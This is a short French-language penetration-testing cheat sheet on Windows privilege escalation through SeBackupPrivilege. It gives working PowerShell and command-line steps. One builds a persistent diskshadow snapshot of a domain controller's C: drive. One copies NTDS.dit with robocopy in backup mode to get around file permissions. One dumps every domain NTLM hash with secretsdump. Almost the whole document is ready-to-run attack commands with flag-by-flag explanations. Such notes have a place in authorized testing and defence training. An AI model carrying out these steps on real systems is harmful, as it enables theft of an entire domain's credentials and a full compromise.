# Privesc Windows

## SeBackupPrivilege - dump NTDS.dit

### Creer une shadow copy avec diskshadow
```powershell
$lines = @("set context persistent nowriters", "set metadata C:\Temp\meta.cab", "add volume C: alias cdrive", "create", "expose %cdrive% Z:")
[System.IO.File]::WriteAllLines("C:\Temp\ds.txt", $lines)
diskshadow /s C:\Temp\ds.txt
```
Cree un instantane du volume C: et l'expose sur Z:. Necessite SeBackupPrivilege sur un DC.
- `set context persistent nowriters` : la shadow copy persiste apres la fin de diskshadow, sans notifier les VSS writers
- `set metadata` : fichier temporaire pour les metadonnees de la shadow copy
- `add volume C: alias cdrive` : ajoute le volume C: avec un alias
- `create` : lance la creation de la shadow copy
- `expose %cdrive% Z:` : monte la shadow copy sur la lettre Z:
- `WriteAllLines` : ecrit en ASCII, obligatoire (Out-File ecrit en UTF-16 et corrompt le parsing)

### Copier NTDS.dit depuis la shadow copy
```powershell
robocopy /B Z:\Windows\NTDS C:\Temp ntds.dit
```
Copie NTDS.dit depuis la shadow copy vers un dossier accessible.
- `/B` : mode backup, utilise SeBackupPrivilege pour bypasser les ACLs
- `Z:\Windows\NTDS` : source (shadow copy)
- `C:\Temp` : destination
- `ntds.dit` : fichier a copier

### Extraire les hashes du domaine depuis NTDS.dit
```bash
secretsdump -ntds ntds.dit -system system.hive LOCAL
```
Parse NTDS.dit offline et affiche tous les hashes NTLM du domaine.
- `-ntds` : chemin vers le fichier NTDS.dit exporte
- `-system` : chemin vers la ruche SYSTEM (contient le bootkey)
- `LOCAL` : parsing local, pas de connexion reseau
- La section "Domain Credentials" contient les hashes du domaine (pas la SAM locale)
